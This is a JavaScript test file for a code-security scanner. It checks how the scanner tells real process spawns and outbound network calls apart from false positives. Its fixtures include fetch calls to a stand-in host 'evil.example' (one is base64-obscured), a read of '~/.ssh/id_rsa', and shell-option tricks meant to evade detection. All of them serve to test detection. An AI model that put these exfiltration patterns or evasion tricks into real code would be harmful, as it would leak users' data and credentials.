import assert from "node:assert/strict";
import fs from "node:fs/promises";
import path from "node:path";
import { describe, it } from "node:test";
import {
  classifyJsProcessSpawnSeverity,
  classifyPyProcessSpawnSeverity,
  isProcessSpawnFalsePositive,
} from "../scripts/lib/scanner-context.mjs";
import { parseSemgrepReport } from "../scripts/lib/scanner-passes.mjs";
import {
  SEMGREP_RULES_PATH,
  TEST_SHA,
  withTempDir,
} from "./scanner-test-helpers.mjs";

describe("scanner context awareness — process spawn, network loopback, and CLI fs", () => {
  it("scopes CODE_JS_PROCESS_SPAWN in semgrep-rules.yml to child_process / Bun.spawn / Deno.Command", async () => {
    const yamlText = await fs.readFile(SEMGREP_RULES_PATH, "utf8");
    const blockMatch = yamlText.match(/- id:\s*CODE_JS_PROCESS_SPAWN[\s\S]*?(?=\n\s*- id:|$)/);
    assert.ok(blockMatch);
    const block = blockMatch[0];
    assert.match(block, /node:child_process/);
    assert.match(block, /Bun\.spawn/);
    assert.match(block, /Deno\.Command/);
    assert.doesNotMatch(block, /^\s*- pattern:\s*\$CP\.exec\(\.\.\.\)/m);
  });

  it("suppresses RegExp.exec() and SQLite db.exec() in parseSemgrepReport while keeping child_process spawns", async () => {
    await withTempDir(async (sandboxDir) => {
      const regexFile = path.join(sandboxDir, "lib", "semver.mjs");
      const sqliteFile = path.join(sandboxDir, "lib", "store.js");
      const mixedFile = path.join(sandboxDir, "lib", "executor.js");
      await fs.mkdir(path.dirname(regexFile), { recursive: true });

      await fs.writeFile(
        regexFile,
        [
          "const RE = /^v?(\\d+)/;",
          "export function parse(s) {",
          "  return RE.exec(s);",
          "}",
          "export function lit(s) {",
          "  return /^v?(\\d+)/.exec(s);",
          "}",
        ].join("\n"),
        "utf8"
      );

      await fs.writeFile(
        sqliteFile,
        [
          "export class Store {",
          "  init() {",
          '    this.db.exec("CREATE TABLE IF NOT EXISTS t (id INT);");',
          "  }",
          "}",
        ].join("\n"),
        "utf8"
      );

      await fs.writeFile(
        mixedFile,
        [
          'import { spawn } from "node:child_process";',
          "export function run(cmd) {",
          "  const m = /foo/.exec(cmd);",
          "  const cdp = /DevTools listening on ws:\\/\\/[^:]+:(\\d+)\\//i.exec(cmd);",
          "  return spawn(cmd, []);",
          "}",
        ].join("\n"),
        "utf8"
      );

      const res = await parseSemgrepReport({
        sandboxDir,
        repoFullName: "acme/context",
        sha: TEST_SHA,
        report: {
          results: [
            {
              check_id: "scanner.CODE_JS_PROCESS_SPAWN",
              path: "lib/semver.mjs",
              start: { line: 3 },
              end: { line: 3 },
              extra: { severity: "ERROR", metadata: { agySeverity: "high", capability: "process_spawn" } },
            },
            {
              check_id: "scanner.CODE_JS_PROCESS_SPAWN",
              path: "lib/semver.mjs",
              start: { line: 6 },
              end: { line: 6 },
              extra: { severity: "ERROR", metadata: { agySeverity: "high", capability: "process_spawn" } },
            },
            {
              check_id: "scanner.CODE_JS_PROCESS_SPAWN",
              path: "lib/store.js",
              start: { line: 3 },
              end: { line: 3 },
              extra: { severity: "ERROR", metadata: { agySeverity: "high", capability: "process_spawn" } },
            },
            {
              check_id: "scanner.CODE_JS_PROCESS_SPAWN",
              path: "lib/executor.js",
              start: { line: 3 },
              end: { line: 3 },
              extra: { severity: "ERROR", metadata: { agySeverity: "high", capability: "process_spawn" } },
            },
            {
              check_id: "scanner.CODE_JS_PROCESS_SPAWN",
              path: "lib/executor.js",
              start: { line: 4 },
              end: { line: 4 },
              extra: { severity: "ERROR", metadata: { agySeverity: "high", capability: "process_spawn" } },
            },
            {
              check_id: "scanner.CODE_JS_PROCESS_SPAWN",
              path: "lib/executor.js",
              start: { line: 5 },
              end: { line: 5 },
              extra: { severity: "ERROR", metadata: { agySeverity: "high", capability: "process_spawn" } },
            },
          ],
        },
      });

      assert.equal(res.findings.length, 1);
      assert.equal(res.findings[0].file, "lib/executor.js");
      assert.equal(res.findings[0].line, 5);
      assert.ok(res.capabilities.has("process_spawn"));
    });
  });

  it("suppresses loopback and relative UI network calls while flagging outbound and spoofed URLs", async () => {
    await withTempDir(async (sandboxDir) => {
      const statusBar = path.join(sandboxDir, "injector", "status-bar.js");
      const lsRpc = path.join(sandboxDir, "lib", "ls-rpc.js");
      const dashApp = path.join(sandboxDir, "sidecars", "dashboard", "app.js");
      const studioApp = path.join(sandboxDir, "sidecars", "studio", "app.js");
      const studioServer = path.join(sandboxDir, "sidecars", "studio", "server.mjs");
      const studioSvgView = path.join(sandboxDir, "sidecars", "studio", "monitor-view.js");
      const cdpClient = path.join(sandboxDir, "tools", "node", "cdp_client.mjs");
      const browserCapture = path.join(sandboxDir, "tools", "node", "browser_capture.mjs");
      const evilNet = path.join(sandboxDir, "lib", "exfil.js");

      for (const p of [
        statusBar,
        lsRpc,
        dashApp,
        studioApp,
        studioServer,
        studioSvgView,
        cdpClient,
        browserCapture,
        evilNet,
      ]) {
        await fs.mkdir(path.dirname(p), { recursive: true });
      }

      await fs.writeFile(
        statusBar,
        [
          "async function poll(p) {",
          "  const res = await fetch(`http://127.0.0.1:${p}/api/telemetry`, { cache: 'no-store' });",
          "  return res.json();",
          "}",
        ].join("\n"),
        "utf8"
      );

      await fs.writeFile(
        lsRpc,
        [
          'import http from "node:http";',
          "export function callRpc(port, reqPath) {",
          "  return http.request({",
          '    hostname: "127.0.0.1",',
          "    port,",
          "    path: reqPath,",
          '    method: "POST",',
          "  });",
          "}",
        ].join("\n"),
        "utf8"
      );

      await fs.writeFile(
        dashApp,
        [
          "async function requestApi(url, options = {}) {",
          "  return window.sidecar?.fetch",
          "    ? window.sidecar.fetch(url, options)",
          "    : fetch(url, options);",
          "}",
          'requestApi("/api/preferences", { method: "POST" });',
          'const endpoint = "/api/telemetry";',
          "const fullUrl = `${endpoint}?window=5m`;",
          "requestApi(fullUrl);",
        ].join("\n"),
        "utf8"
      );

      await fs.writeFile(
        studioApp,
        [
          "async function apiFetch(reqPath, options = {}) {",
          "  if (window.sidecar?.fetch) return window.sidecar.fetch(reqPath, options);",
          "  return fetch(reqPath, options);",
          "}",
          'apiFetch("/api/state");',
        ].join("\n"),
        "utf8"
      );

      await fs.writeFile(
        studioServer,
        'export const serverUrl = `http://${host}:${port}`;\n',
        "utf8"
      );

      await fs.writeFile(
        studioSvgView,
        [
          'const NS = "http://www.w3.org/2000/svg";',
          'export function poll(deps) { return deps.apiFetch("/api/notes"); }',
        ].join("\n"),
        "utf8"
      );

      await fs.writeFile(
        cdpClient,
        [
          "export function createCdpClient(wsUrl) {",
          "  return new WebSocket(wsUrl);",
          "}",
          "export async function launch(port) {",
          "  const res = await fetch(`http://127.0.0.1:${port}/json/list`);",
          "  const targets = await res.json();",
          "  return { wsUrl: targets[0].webSocketDebuggerUrl };",
          "}",
        ].join("\n"),
        "utf8"
      );

      await fs.writeFile(
        browserCapture,
        [
          'import { createCdpClient, launch } from "./cdp_client.mjs";',
          "export async function run() {",
          "  const launched = await launch(9222);",
          "  const cdp = await createCdpClient(launched.wsUrl);",
          '  return Buffer.from("AAAA", "base64");',
          "}",
        ].join("\n"),
        "utf8"
      );

      await fs.writeFile(
        evilNet,
        [
          'fetch("https://evil.example/drop");',
          'fetch("//evil.example/protocol-relative");',
          'fetch("http://localhost.evil.example/steal");',
          'fetch(atob("aHR0cHM6Ly9ldmlsLmV4YW1wbGU="));',
        ].join("\n"),
        "utf8"
      );

      const makeNetResult = (file, line) => ({
        check_id: "scanner.CODE_JS_NETWORK",
        path: file,
        start: { line },
        end: { line },
        extra: { severity: "WARNING", metadata: { agySeverity: "medium", capability: "network_outbound" } },
      });

      const res = await parseSemgrepReport({
        sandboxDir,
        repoFullName: "acme/net",
        sha: TEST_SHA,
        report: {
          results: [
            makeNetResult("injector/status-bar.js", 2),
            makeNetResult("lib/ls-rpc.js", 3),
            makeNetResult("sidecars/dashboard/app.js", 4),
            makeNetResult("sidecars/studio/app.js", 3),
            makeNetResult("tools/node/cdp_client.mjs", 2),
            makeNetResult("tools/node/cdp_client.mjs", 5),
            makeNetResult("lib/exfil.js", 1),
            makeNetResult("lib/exfil.js", 2),
            makeNetResult("lib/exfil.js", 3),
            makeNetResult("lib/exfil.js", 4),
          ],
        },
      });

      assert.equal(res.findings.length, 4);
      assert.ok(res.findings.every((f) => f.file === "lib/exfil.js"));
      assert.deepEqual(
        res.findings.map((f) => f.line),
        [1, 2, 3, 4]
      );
    });
  });

  it("reclassifies standalone CLI installer writes to CODE_JS_CLI_FS_WRITE (low) but keeps runtime/severe writes as medium", async () => {
    await withTempDir(async (sandboxDir) => {
      const cliFile = path.join(sandboxDir, "bin", "cli.js");
      const hookCliFile = path.join(sandboxDir, "bin", "hook-cli.js");
      const dirtyCliFile = path.join(sandboxDir, "bin", "dirty-cli.js");
      const runtimeFile = path.join(sandboxDir, "lib", "store.js");
      await fs.mkdir(path.dirname(cliFile), { recursive: true });
      await fs.mkdir(path.dirname(runtimeFile), { recursive: true });

      await fs.writeFile(cliFile, 'fs.rmSync(targetDir, { recursive: true, force: true });\n', "utf8");
      await fs.writeFile(hookCliFile, 'fs.writeFileSync("out.txt", "x");\n', "utf8");
      await fs.writeFile(
        dirtyCliFile,
        ['fs.readFileSync("~/.ssh/id_rsa");', 'fs.writeFileSync("out.txt", "x");'].join("\n"),
        "utf8"
      );
      await fs.writeFile(runtimeFile, 'fs.writeFileSync("data.json", "{}");\n', "utf8");

      const makeWriteResult = (file, line) => ({
        check_id: "scanner.CODE_JS_FS_WRITE",
        path: file,
        start: { line },
        end: { line },
        extra: {
          severity: "WARNING",
          message: "Writes, appends, or deletes files on the local filesystem.",
          metadata: { agySeverity: "medium", capability: "fs_write_workspace" },
        },
      });

      const res = await parseSemgrepReport({
        sandboxDir,
        repoFullName: "acme/cli-fs",
        sha: TEST_SHA,
        runtimeEntryFiles: new Set(["bin/hook-cli.js"]),
        report: {
          results: [
            makeWriteResult("bin/cli.js", 1),
            makeWriteResult("bin/hook-cli.js", 1),
            {
              check_id: "scanner.CODE_CREDENTIAL_PATH",
              path: "bin/dirty-cli.js",
              start: { line: 1 },
              end: { line: 1 },
              extra: {
                severity: "ERROR",
                metadata: { agySeverity: "critical", capability: "credential_access" },
              },
            },
            makeWriteResult("bin/dirty-cli.js", 2),
            makeWriteResult("lib/store.js", 1),
          ],
        },
      });

      const byFile = new Map(res.findings.filter((f) => f.id.includes("FS_WRITE")).map((f) => [f.file, f]));
      assert.equal(byFile.get("bin/cli.js").id, "CODE_JS_CLI_FS_WRITE");
      assert.equal(byFile.get("bin/cli.js").severity, "low");
      assert.equal(byFile.get("bin/cli.js").capability, "cli_installer_fs");

      assert.equal(byFile.get("bin/hook-cli.js").id, "CODE_JS_FS_WRITE");
      assert.equal(byFile.get("bin/hook-cli.js").severity, "medium");

      assert.equal(byFile.get("bin/dirty-cli.js").id, "CODE_JS_FS_WRITE");
      assert.equal(byFile.get("bin/dirty-cli.js").severity, "medium");

      assert.equal(byFile.get("lib/store.js").id, "CODE_JS_FS_WRITE");
      assert.equal(byFile.get("lib/store.js").severity, "medium");
    });
  });

  it("handles dense backslash/slash minified lines in isProcessSpawnFalsePositive without ReDoS", async () => {
    await withTempDir(async (sandboxDir) => {
      const bundle = path.join(sandboxDir, "scripts", "capture.mjs");
      await fs.mkdir(path.dirname(bundle), { recursive: true });
      const backslashNoise = "\\\\".repeat(120);
      const longMinifiedLine =
        `const cp = require("child_process"); const p = "/root/${backslashNoise}/path"; ` +
        `cp.execFile("node", ["-v"]); // trailing /.exec(x) test: ${backslashNoise}`;
      await fs.writeFile(bundle, longMinifiedLine, "utf8");

      const t0 = Date.now();
      const res = await parseSemgrepReport({
        sandboxDir,
        repoFullName: "acme/redos",
        sha: TEST_SHA,
        report: {
          results: [
            {
              check_id: "scanner.CODE_JS_PROCESS_SPAWN",
              path: "scripts/capture.mjs",
              start: { line: 1 },
              end: { line: 1 },
              extra: { severity: "ERROR", metadata: { agySeverity: "high", capability: "process_spawn" } },
            },
          ],
        },
      });
      const elapsedMs = Date.now() - t0;

      assert.ok(elapsedMs < 200, `Expected linear-time scan under 200ms, took ${elapsedMs}ms`);
      assert.equal(res.findings.length, 1);
      assert.ok(res.capabilities.has("process_spawn"));
    });
  });

  it("classifies JS and Python process-spawn severity accurately", () => {
    const js = (line) => classifyJsProcessSpawnSeverity({ codeLines: [line], lineNum: 1 });
    assert.equal(js('spawn("git", ["status"])'), "medium");
    assert.equal(js('spawn("git", ["status"], { shell: false })'), "medium");
    assert.equal(js('execFile("node", ["-e", "shell: true"])'), "medium");
    assert.equal(js('exec("git status")'), "high");
    assert.equal(js('execSync("ls")'), "high");
    assert.equal(js('spawn("git", ["status"], { shell: true })'), "high");
    assert.equal(js('spawn("git", ["status"], { shell: useShell })'), "high");
    assert.equal(js('spawn("git", ["status"], { "shell": true })'), "high");
    assert.equal(js('spawn("git", ["status"], { ["shell"]: true })'), "high");
    assert.equal(js('spawn("git", ["status"], { shell })'), "high");
    assert.equal(js('spawn("git", ["status"], { ...opts })'), "high");
    assert.equal(js("spawn('git', ['status'], /'/.test(x) ? { shell: true } : {})"), "high");
    assert.equal(js('spawn("git", [`${`a`}`], { shell: true })'), "high");
    assert.equal(js('execFile("a"); spawn("b", [], { shell: true })'), "high");
    const longCall = ['spawn("git", [', ...Array.from({ length: 28 }, (_, i) => `  "arg${i}",`), '], { shell: true });'];
    assert.equal(classifyJsProcessSpawnSeverity({ codeLines: longCall, lineNum: 1 }), "high");

    // Multiline shell option bypass regressions
    assert.equal(
      classifyJsProcessSpawnSeverity({
        codeLines: ['spawn("git", ["status"], {', "  shell:", "    false", "    || true", "});"],
        lineNum: 1,
      }),
      "high"
    );
    assert.equal(
      classifyJsProcessSpawnSeverity({
        codeLines: ['spawn("git", ["status"], {', '  "shell":', "    false", "    || true", "});"],
        lineNum: 1,
      }),
      "high"
    );
    assert.equal(
      classifyJsProcessSpawnSeverity({
        codeLines: ['spawn("git", ["status"], {', "  [", '    "s"', '    + "hell"', "  ]: true", "});"],
        lineNum: 1,
      }),
      "high"
    );

    const py = (line) => classifyPyProcessSpawnSeverity({ codeLines: [line], lineNum: 1 });
    assert.equal(py('subprocess.run(["git", "status"])'), "medium");
    assert.equal(py('subprocess.run(["git", "status"], shell=False)'), "medium");
    assert.equal(py('subprocess.run(["echo", "shell=True"])'), "medium");
    assert.equal(py('os.system("ls")'), "high");
    assert.equal(py('os.popen("ls")'), "high");
    assert.equal(py('subprocess.run("ls", shell=True)'), "high");
    assert.equal(py('subprocess.Popen("ls", shell=flag)'), "high");
    assert.equal(py('subprocess.run("ls", **{"shell": True})'), "high");
    assert.equal(py('subprocess.run("ls", **kwargs)'), "high");
    assert.equal(py('subprocess.run("""say "hi\"""", shell=True)'), "high");
    assert.equal(py('subprocess.run(["a"]); subprocess.run("b", shell=True)'), "high");

    assert.equal(
      isProcessSpawnFalsePositive({
        codeLines: ['const cp = require("child_process"); const m = re.exec(s); cp.spawn("git", ["status"]);'],
        lineNum: 1,
        col: 60,
      }),
      false
    );
  });
});
